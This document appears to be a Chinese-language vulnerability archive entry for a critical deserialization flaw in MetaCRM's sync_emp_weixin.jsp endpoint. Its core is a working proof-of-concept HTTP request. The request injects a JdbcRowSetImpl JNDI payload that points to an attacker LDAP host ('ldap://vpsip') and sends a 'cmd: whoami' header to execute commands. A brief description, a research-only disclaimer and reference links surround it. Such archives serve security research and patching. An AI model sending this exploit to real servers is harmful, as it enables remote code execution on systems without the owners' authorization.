---
title: MetaCRM sync_emp_weixin 反序列化漏洞
cve: ''
severity: 严重
type: 反序列化漏洞
vendor: ''
product: MetaCRM
published: '2024-11-18'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/4c7c5a30-40a5-4c88-904d-f5d3336f8a7c
biupoc_url: https://poc.biu.life/ti/RfoMdWIIOeuNhihlfs1h_sqdNaG1HSUw2ggkO1ThWg53Wk4qLG7ej-u2Y6dAj9x3A6yZS1v5GqX4lWN8n6c3xw1WIw
references:
- https://cn-sec.com/archives/3361033.html
- https://www.secevery.com/toBugInfo?id=1858471445124661249
- https://github.com/laoa1573/wy876/blob/main/wpoc/%E7%BE%8E%E7%89%B9CRM%E7%B3%BB%E7%BB%9F/%E7%BE%8E%E7%89%B9CRM%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3sync_emp_weixin%E5%AD%98%E5%9C%A8%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-8418.html
- https://github.com/Nriver/wy876-POC
- https://cn-sec.com/archives/tag/emp
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
---

# MetaCRM sync_emp_weixin 反序列化漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RfoMdWIIOeuNhihlfs1h_sqdNaG1HSUw2ggkO1ThWg53Wk4qLG7ej-u2Y6dAj9x3A6yZS1v5GqX4lWN8n6c3xw1WIw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：反序列化漏洞
- **影响产品**：MetaCRM
- **收录日期**：2024-11-18
- **PoC 状态**：Public

## 描述

反序列化漏洞主要发生在应用程序未对用户输入的序列化字符串进行充分检查的情况下，攻击者可以通过构造恶意的序列化数据来进行攻击，从而控制应用程序的行为，执行任意代码，访问或修改敏感数据，甚至可能导致整个系统的控制权被攻陷。

## PoC

```http
GET /weixin/admin/sync_emp_weixin.jsp?emp_json=[{%22@type%22:%22[com.sun.rowset.JdbcRowSetImpl%22[{,%22dataSourceName%22:%22ldap://vpsip%22,%22autoCommit%22:true}] HTTP/1.1
Host: 
cmd: whoami
```

独立文件：[`pocs/2024/2024_metacrm-sync-emp-weixin-反序列化漏洞.http`](../../pocs/2024/2024_metacrm-sync-emp-weixin-反序列化漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/4c7c5a30-40a5-4c88-904d-f5d3336f8a7c
- https://cn-sec.com/archives/3361033.html
- https://www.secevery.com/toBugInfo?id=1858471445124661249
- https://github.com/laoa1573/wy876/blob/main/wpoc/%E7%BE%8E%E7%89%B9CRM%E7%B3%BB%E7%BB%9F/%E7%BE%8E%E7%89%B9CRM%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3sync_emp_weixin%E5%AD%98%E5%9C%A8%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-8418.html
- https://github.com/Nriver/wy876-POC
- https://cn-sec.com/archives/tag/emp
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11
